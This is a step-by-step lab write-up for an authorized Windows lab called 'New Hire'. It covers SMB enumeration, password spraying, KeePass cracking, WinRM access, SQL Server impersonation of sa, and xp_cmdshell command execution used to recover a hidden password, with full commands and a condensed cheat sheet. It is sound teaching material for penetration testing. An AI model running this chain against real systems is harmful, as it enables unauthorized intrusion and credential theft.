# New Hire (10.1.34.97) — Step-by-Step Teaching Guide

This guide explains *how* the New Hire box was solved, in the order I actually did it,
with the commands, the output to look for, and the reasoning behind each step. It is
written so someone who has never done a Windows lab can follow along.

> Use this only on machines you are authorized to test. The target here is the
> HTB-hosted OSCP-LK "New Hire" lab.

**The answer is not Fred Green's password.** That is the trap. The room asks for the
password of the local account literally named `sysadmin`, and it is hidden in
`C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents\ssh.lnk`. Getting there requires a SQL
Server impersonation step that is easy to miss if you stop at the first WinRM shell.

---

## 0. What you need

| Tool | Why |
|---|---|
| `nmap` | port and service discovery |
| `smbclient` | browse SMB shares and upload/download files |
| `nxc` / `netexec` (older name: `crackmapexec`) | validate creds, enumerate shares, run WinRM commands |
| `john` + `keepass2john` | crack the KeePass database |
| `kppy` (pip) | read old KeePass 1.x `.kdb` files |
| `pdftotext` | read the PDFs found on the share |
| `sqlcmd` (on the target) | query the local SQL Server over WinRM |
| `python3`, `base64`, `strings` | decode and inspect the extracted `.lnk` |

Set a working directory and keep evidence as you go:

```bash
mkdir -p ~/New_Hire/evidence
cd ~/New_Hire
```

---

## 1. Confirm the target is alive (and don't trust ping alone)

```bash
ping -c 2 -W 2 10.1.34.97
```

A reply with `ttl=126` suggests Windows. But ICMP can be filtered while TCP is open,
so always follow up with `nmap -Pn`.

---

## 2. Full port scan

Run a fast full-TCP scan and a targeted service scan in parallel. The quick one gives
you something to work with while the full scan runs.

```bash
# Full TCP
nmap -Pn -p- -T4 --min-rate 2000 --open -oN evidence/ports.txt 10.1.34.97

# Targeted service scan
nmap -Pn -sV -sC -p21,22,25,53,80,88,110,139,443,445,1433,3306,3389,5985,5986,8080,8443 \
     -T4 -oN evidence/services_quick.txt 10.1.34.97
```

What I got:

```
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
3389/tcp  open  ms-wbt-server
5985/tcp  open  http (WinRM)
49669/tcp open  unknown
```

Everything else (80/443/22/21/1433/3306...) was **filtered**. There is no web app to
attack: the way in is Windows credentials over SMB, RDP or WinRM.

> **Important:** 1433 being filtered does *not* mean there is no SQL Server. A service
> bound to `127.0.0.1` is invisible to an external scan but reachable from a shell on
> the box. That distinction is the whole second half of this lab.

> Tip: if an `nmap` script scan times out, the host is probably rate-limiting you.
> Re-run with fewer scripts and `-T3` instead of assuming the service is broken.

---

## 3. Identify the host

```bash
nmap -Pn -sT -p445,3389 --script smb-os-discovery,rdp-ntlm-info -T3 10.1.34.97
nxc smb 10.1.34.97 -u guest -p ''
```

Key facts:

- Windows Server 2022, build 20348
- Hostname/domain: `WIN-0MTGMLVOBBO` (standalone workgroup, no Active Directory)
- SMB signing on, SMBv1 off
- WinRM (5985) is enabled

A workgroup means there is no domain controller to Kerberoast or ACL-abuse. You are
looking for **local** credentials and **files on shares**.

---

## 4. SMB share enumeration (the key step)

Anonymous SMB is worth trying on every Windows box:

```bash
smbclient -L //10.1.34.97 -N
```

Output:

```
ADMIN$   Disk  Remote Admin
C$       Disk  Default share
HR       Disk
IPC$     IPC   Remote IPC
IT       Disk
```

Two custom shares: `HR` and `IT`. Try to list them anonymously:

```bash
smbclient "//10.1.34.97/HR" -N -c "recurse ON; ls"
smbclient "//10.1.34.97/IT" -N -c "recurse ON; ls"
```

`HR` lists; `IT` returns `NT_STATUS_ACCESS_DENIED`. That is the design:
`HR` is the way in, `IT` is the goal.

Download the HR files:

```bash
mkdir -p evidence/HR
for f in employees.eml New_Employees.pdf PerformanceReport.pdf Recommendation.doc; do
  smbclient "//10.1.34.97/HR" -N -c "get \"$f\""
done
```

---

## 5. Read what you found (don't skip the boring files)

```bash
cat employees.eml
pdftotext New_Employees.pdf -
pdftotext PerformanceReport.pdf -
antiword Recommendation.doc 2>/dev/null || catdoc Recommendation.doc
```

`employees.eml` gives you the whole first phase:

```
Accounts for new employees have been set up, temporary password is MegaCorp2026!
They will have to change the password once they login.
```

`New_Employees.pdf` gives you the names:

```
Alvin Glein, Finance
Jen Daya, Data Analyst
Tim Torner, Junior Helpdesk
Jose Castillo, Sales
```

Usernames are almost always `first.last`, so the candidate list is:

```bash
printf 'alvin.glein\njen.daya\ntim.torner\njose.castillo\nlynda.smith\nfred.green\n' > evidence/users.txt
```

The other two documents (performance report, reference letter) are noise. Read them
anyway so you can say you ruled them out.

---

## 6. Spray the temporary password (carefully)

One password, a handful of usernames, one attempt each. No lockout risk at this size.

```bash
nxc smb 10.1.34.97 -u evidence/users.txt -p 'MegaCorp2026!' --continue-on-success
```

Output:

```
[+] ...\alvin.glein:MegaCorp2026! (Guest)
[+] ...\jen.daya:MegaCorp2026! (Guest)
[+] ...\tim.torner:MegaCorp2026!
[+] ...\jose.castillo:MegaCorp2026!
[+] ...\lynda.smith:MegaCorp2026! (Guest)
[-] ...\fred.green:MegaCorp2026! STATUS_LOGON_FAILURE
```

### How to read this correctly

- The `(Guest)` tag means netexec fell back to a **guest session**. Those are *not*
  real logins; alvin, jen and lynda are decoys/invalid users.
- The real hits are `tim.torner` and `jose.castillo`.
- This is the single most common beginner mistake with netexec: counting `[+]` lines
  without reading the `(Guest)` marker.

---

## 7. Use the new-hire account to reach the IT share

```bash
smbclient "//10.1.34.97/IT" -U 'tim.torner%MegaCorp2026!' -c "recurse ON; ls"
```

Files:

```
cisco_b_install-guide.pdf
Database.kdb          <-- KeePass database
Exchange_migration.pdf
PsExec64.exe
putty.exe
readerdc_es_xa_crd_install.exe
Service proposal.pdf
```

Download them:

```bash
mkdir -p evidence/IT && cd evidence/IT
for f in "cisco_b_install-guide.pdf" "Database.kdb" "Exchange_migration.pdf" \
         "PsExec64.exe" "putty.exe" "readerdc_es_xa_crd_install.exe" "Service proposal.pdf"; do
  smbclient "//10.1.34.97/IT" -U 'tim.torner%MegaCorp2026!' -c "get \"$f\"" >/dev/null
done
```

`Database.kdb` is the prize. The PDFs are generic vendor documents with no
credentials (I checked with `pdftotext` + grep). The `.exe` files are just tools.

---

## 8. Crack the KeePass master password

Old `.kdb` files are KeePass **1.x**, not KDBX. Use `keepass2john` and John:

```bash
keepass2john Database.kdb > kdb.hash
john --format=KeePass --wordlist=/usr/share/wordlists/rockyou.txt kdb.hash
```

Result:

```
princess         (Database.kdb)
1g 0:00:00:00 DONE
```

It cracks almost instantly because `princess` is near the top of rockyou.

> Lesson: always try the first 20k lines of rockyou before planning a multi-hour GPU
> run. Check `john --show` after a few seconds; don't assume it will take hours.

Save the proof:

```bash
john --show --format=KeePass kdb.hash | tee ../keepass_cracked.txt
```

---

## 9. Read the KeePass database

`pykeepass` only reads KDBX. For KeePass 1.x use **kppy**:

```bash
python3 -m pip install --break-system-packages kppy
python3 - <<'PY'
from kppy.database import KPDBv1
db = KPDBv1('Database.kdb', 'princess')
db.load()
for g in db.groups:
    for e in g.entries:
        print(g.title, "|", e.title, "|", e.username, "|", e.password)
db.close()
PY
```

Entries:

```
General | Meta-Info (UI state, ignore)
General | Meta-Info
General | Meta-Info
Windows | Fred Green     |              | 7ERRI9Q0YEfvJYF
Windows |                | testaccount  | noodlebooger90000
Windows |                | legacyadmin  | hrCrazh5zKagLPQiD6wM
```

Save the dump to `evidence/keepass_entries.txt`.

---

## 10. Validate the credentials — and avoid the decoy answer

```bash
nxc smb 10.1.34.97 -u fred.green  -p '7ERRI9Q0YEfvJYF'      --shares
nxc smb 10.1.34.97 -u testaccount -p 'noodlebooger90000'    --shares
nxc smb 10.1.34.97 -u legacyadmin -p 'hrCrazh5zKagLPQiD6wM' --shares
nxc winrm 10.1.34.97 -u fred.green -p '7ERRI9Q0YEfvJYF'
nxc rdp  10.1.34.97 -u fred.green -p '7ERRI9Q0YEfvJYF'
```

Results:

- `fred.green` → real login, `HR READ`, `IT READ,WRITE`, and WinRM works.
- `testaccount` and `legacyadmin` → `(Guest)` again. **Decoys.**
- Fred's account comment says `SysAdmin`:

```bash
nxc winrm 10.1.34.97 -u fred.green -p '7ERRI9Q0YEfvJYF' -x 'net user fred.green'
```

```
User name                    fred.green
Full Name                    Fred Green
Comment                      SysAdmin
Local Group Memberships      *Remote Management Use*Users
```

### Why you should NOT answer `7ERRI9Q0YEfvJYF`

That comment is bait. `net user` also lists an actual local account named `sysadmin`:

```
User accounts for \\WIN-0MTGMLVOBBO
Administrator  DefaultAccount  fred.green
Guest          jose.castillo   sysadmin
tim.torner     WDAGUtilityAccount
```

The question asks for the password of **the sysadmin user**. There is a real account
with that exact name, and it is not Fred. Treat Fred as the foothold and keep going.

---

## 11. WinRM foothold and local enumeration

You already have WinRM as Fred. Check what he can do:

```bash
nxc winrm 10.1.34.97 -u fred.green -p '7ERRI9Q0YEfvJYF' -x 'whoami; whoami /groups; whoami /priv; net user'
```

Findings:

- Fred is only in `Users` + `Remote Management Users` → **not** a local admin.
- Only `SeChangeNotifyPrivilege` and `SeIncreaseWorkingSetPrivilege` → no easy token
  abuse.
- `netexec` printing `Pwn3d!` only means "WinRM works", not "I am Administrator".

Fred cannot read the service control manager, but he *can* read service registry keys.
That reveals what is installed and which account it runs as:

```
MSSQL$SQLEXPRESS : .\sysadmin
SQLAgent$SQLEXPRESS : LocalSystem
SQLBrowser : NT AUTHORITY\LOCALSERVICE
```

This is the local account named `sysadmin` — the SQL Server service account. It is a
separate secret from Fred's password.

Check where SQL listens:

```bash
nxc winrm 10.1.34.97 -u fred.green -p '7ERRI9Q0YEfvJYF' -x 'netstat -ano | findstr 1433'
```

It is bound to `127.0.0.1:1433`, which is why the external nmap saw nothing. Because
you already have WinRM, you do **not** need a tunnel — just run `sqlcmd` on the box.

```bash
nxc winrm 10.1.34.97 -u fred.green -p '7ERRI9Q0YEfvJYF' \
  -x 'sqlcmd -S 127.0.0.1 -E -C -Q "select suser_sname(), is_srvrolemember(''sysadmin'')"'
```

Output:

```
WIN-0MTGMLVOBBO\fred.green   0
```

Fred is a normal SQL login, not a sysadmin. On its own that looks like a dead end.
The next step is to check what Fred is allowed to *impersonate*.

---

## 12. SQL Server login impersonation (the pivot)

### The concept

SQL Server supports:

```sql
GRANT IMPERSONATE ON LOGIN::<login> TO <login>
```

This lets one SQL login temporarily act with the full privileges of another using:

```sql
EXECUTE AS LOGIN = '<login>';
```

The point is legitimate delegation — a service account that needs to act as a
reporting account, for example. The risk is that impersonation grants are easy to
create and easy to forget, and they do not show up in a normal Windows group review.
If a low-privileged login has `IMPERSONATE` on `sa`, that login can become `sa`
without ever knowing the `sa` password.

### Enumerate it

```sql
SELECT pr.name AS grantee, p.permission_name, p.state_desc, e.name AS target
FROM sys.server_permissions p
JOIN sys.server_principals pr ON p.grantee_principal_id = pr.principal_id
LEFT JOIN sys.server_principals e ON p.major_id = e.principal_id
WHERE p.permission_name = 'IMPERSONATE';
```

Output on this box:

```
grantee                      permission_name  state_desc  target
---------------------------  ---------------  ----------  ------
WIN-0MTGMLVOBBO\fred.green   IMPERSONATE      GRANT       sa
```

Fred has `IMPERSONATE` on `sa`.

### Use it

```sql
EXECUTE AS LOGIN = 'sa';
SELECT SUSER_SNAME() AS now_user, IS_SRVROLEMEMBER('sysadmin') AS is_sa;
```

```
now_user  is_sa
--------  -----
sa        1
```

You are now `sa`, the SQL Server system administrator. That gives full server
configuration control — including the ability to re-enable features that are off by
default.

> Practical tip: put the SQL in a `.sql` file, upload it to `C:\IT` using Fred's
> write access, and run it with
> `sqlcmd -S 127.0.0.1 -E -C -i C:\IT\imp.sql` over WinRM. Delete the file afterwards.
> This avoids painful quote escaping through `nxc -x`.

---

## 13. Enable `xp_cmdshell` → OS command execution

`sa` can enable `xp_cmdshell`, an extended stored procedure that runs OS commands
under the Windows account the SQL service runs as. It is disabled by default because
it turns "SQL admin" into "OS command execution".

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

Output:

```
output
------------------------
win-0mtgmlvobbo\sysadmin
```

That is the exact account whose password the room wants. Database-level
impersonation has become OS-level code execution as `.\sysadmin`.

---

## 14. Read `sysadmin`'s `ssh.lnk`

`xp_cmdshell` runs as `sysadmin`, so it can read the profile that Fred could not:

```sql
EXEC xp_cmdshell 'cmd /c dir "C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents" /a';
```

Among the files is:

```
ssh.lnk    1,500 bytes
```

A `.lnk` is a Windows shortcut. The interesting part is usually the command-line
arguments, stored as UTF-16LE. Do **not** cat it through the SQL text output — binary
data gets mangled. Encode it to base64 on the target, then decode locally.

```sql
EXEC xp_cmdshell 'powershell -c "[Convert]::ToBase64String([IO.File]::ReadAllBytes(''C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents\ssh.lnk''))"';
```

The base64 comes back in chunks. Join the chunks, pad to a multiple of four, and decode:

```bash
python3 - <<'PY'
import re, base64
chunks = []
for line in open('lnk_b64_raw.txt', errors='ignore'):
    if 'WIN-0MTGMLVOBBO  ' in line:
        v = line.split('WIN-0MTGMLVOBBO  ', 1)[1].strip()
        if re.fullmatch(r'[A-Za-z0-9+/=]+', v) and len(v) > 20:
            chunks.append(v)
b64 = ''.join(chunks)
b64 += '=' * ((4 - len(b64) % 4) % 4)
open('ssh.lnk', 'wb').write(base64.b64decode(b64))
PY
```

Inspect it:

```bash
file ssh.lnk
strings -e l -n 4 ssh.lnk
```

Output:

```
ssh.lnk: MS Windows shortcut, ... LocalBasePath "C:\Windows\System32\OpenSSH\ssh.exe"

Windows
System32
OpenSSH
ssh.exe
)..\..\..\Windows\System32\OpenSSH\ssh.exe
C:\Windows\System32\OpenSSH#admin@10.0.0.1 -p RRxcgEJSpZPnQAR90
OpenSSH (C:\Windows\System32)
S-1-5-21-2387301235-874641830-263055908-500
ssh.exe
Application
C:\Windows\System32\OpenSSH\ssh.exe
```

The key line:

```
admin@10.0.0.1 -p RRxcgEJSpZPnQAR90
```

This is an SSH command; `-p` is followed by the password.

---

## 15. Validate the password (never skip this)

```bash
nxc smb   10.1.34.97 -u sysadmin -p 'RRxcgEJSpZPnQAR90'
nxc winrm 10.1.34.97 -u sysadmin -p 'RRxcgEJSpZPnQAR90'
```

Output:

```
SMB   ... [+] WIN-0MTGMLVOBBO\sysadmin:RRxcgEJSpZPnQAR90
WINRM ... [+] WIN-0MTGMLVOBBO\sysadmin:RRxcgEJSpZPnQAR90 (Pwn3d!)
```

The built-in `Administrator` account reuses the same password:

```bash
nxc smb 10.1.34.97 -u Administrator -p 'RRxcgEJSpZPnQAR90'
# [+] WIN-0MTGMLVOBBO\Administrator:RRxcgEJSpZPnQAR90 (Pwn3d!)
```

### Answer

```
RRxcgEJSpZPnQAR90
```

Source: `C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents\ssh.lnk` →
`admin@10.0.0.1 -p RRxcgEJSpZPnQAR90`, reached via
`fred.green` WinRM → local MSSQL → `IMPERSONATE sa` → `xp_cmdshell`.

---

## 16. Clean up after yourself

Turning on `xp_cmdshell` and uploading query files changes the target. Put it back:

```sql
EXECUTE AS LOGIN = 'sa';
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 0; RECONFIGURE;
EXEC sp_configure 'show advanced options', 0; RECONFIGURE;
```

Order matters: if you turn `show advanced options` off first, `sp_configure` can no
longer see `xp_cmdshell` and refuses to change it.

Then delete the helper files from `C:\IT`:

```bash
smbclient "//10.1.34.97/IT" -U 'fred.green%7ERRI9Q0YEfvJYF' \
  -c 'del imp.sql; del runlnk.sql; del runlnk2.sql; del lnk.ps1'
```

---

## 17. Reproduce it from scratch — condensed cheat sheet

```bash
# 1. Scan
nmap -Pn -p- -T4 --min-rate 2000 --open 10.1.34.97
nmap -Pn -sV -sC -p135,139,445,3389,5985 10.1.34.97

# 2. Anonymous SMB
smbclient -L //10.1.34.97 -N
smbclient "//10.1.34.97/HR" -N -c "recurse ON; ls"

# 3. Pull HR, read email -> temp password: MegaCorp2026!

# 4. Spray new-hire names
nxc smb 10.1.34.97 -u users.txt -p 'MegaCorp2026!' --continue-on-success
#    Real: tim.torner (and jose.castillo)

# 5. IT share as tim -> download Database.kdb

# 6. Crack + read KeePass
keepass2john Database.kdb > kdb.hash
john --format=KeePass --wordlist=rockyou.txt kdb.hash   # -> princess
#    kppy -> Fred Green : 7ERRI9Q0YEfvJYF

# 7. WinRM as Fred
nxc winrm 10.1.34.97 -u fred.green -p '7ERRI9Q0YEfvJYF' -x 'whoami; net user'

# 8. Local SQL discovery
#    MSSQL$SQLEXPRESS runs as .\sysadmin, listens on 127.0.0.1:1433

# 9. SQL impersonation + xp_cmdshell
#    EXECUTE AS LOGIN='sa'; enable xp_cmdshell; EXEC xp_cmdshell 'whoami'
#    -> win-0mtgmlvobbo\sysadmin

# 10. Extract ssh.lnk as base64, decode locally
strings -e l ssh.lnk | grep -- '-p'
#    admin@10.0.0.1 -p RRxcgEJSpZPnQAR90

# 11. Validate and answer
nxc smb   10.1.34.97 -u sysadmin -p 'RRxcgEJSpZPnQAR90'
nxc winrm 10.1.34.97 -u sysadmin -p 'RRxcgEJSpZPnQAR90'
#    ANSWER: RRxcgEJSpZPnQAR90
```

---

## 18. Common traps in this lab

1. **Do not trust `[+]` without `(Guest)`.** It is the difference between a real
   account and a guest fallback.
2. **Do not assume "Pwn3d!" = admin.** Check `whoami /groups` and
   `net localgroup administrators`.
3. **Old KeePass files are `.kdb`, not `.kdbx`.** `pykeepass` will say
   "Not a KeePass database"; use `kppy` (or `kpcli`) after cracking.
4. **Try rockyou's top entries first.** The master password here is `princess`;
   a full 14M-word run would have been a waste of hours.
5. **The new-hire accounts are "must change password".** RDP will connect at the
   NLA layer and then reset. SMB file access still works, which is enough.
6. **There are decoy credentials in the KeePass DB.** Validate every entry; only
   one of the three is a real account.
7. **Fred's `SysAdmin` comment is a decoy.** The actual account named `sysadmin`
   is a separate local user. Read `net user` (with no arguments) and compare.
8. **A filtered 1433 does not mean no SQL.** Check `netstat` from a shell and
   remember loopback-only services.
9. **Enumerate SQL impersonation.** `enum_impersonate` (or the
   `sys.server_permissions` query) is a one-line check that can hand you `sa`.
10. **A `.lnk` can hold a password.** Read its arguments, not just its target.
11. **Validate before reporting.** A password is only the answer once a real
    service accepts it.

---

## 19. Where the evidence lives

```
/home/shrdx/New_Hire/
├── New_Hire_Walkthrough.txt   full narrative write-up
├── answers.txt                question -> answer
├── Guide.md                   this guide
└── evidence/
    ├── ports.txt
    ├── services_quick.txt
    ├── services_detail.txt
    ├── HR/                    employees.eml, PDFs, doc
    ├── IT/                    Database.kdb, kdb.hash, PDFs, exes
    ├── keepass_cracked.txt
    ├── keepass_entries.txt
    ├── kp_creds.txt
    ├── user.txt
    ├── svc_out.txt            MSSQL$SQLEXPRESS -> .\sysadmin
    ├── imp.sql                impersonation + xp_cmdshell + profile listing
    ├── runlnk2.sql            base64 extraction of ssh.lnk
    ├── lnk_b64_raw.txt        raw base64 from the target
    ├── ssh.lnk                extracted shortcut
    ├── ssh_lnk_strings.txt    proof of -p RRxcgEJSpZPnQAR90
    ├── sysadmin_valid_smb.txt
    ├── sysadmin_valid_winrm.txt
    └── sysadmin_info.txt
```
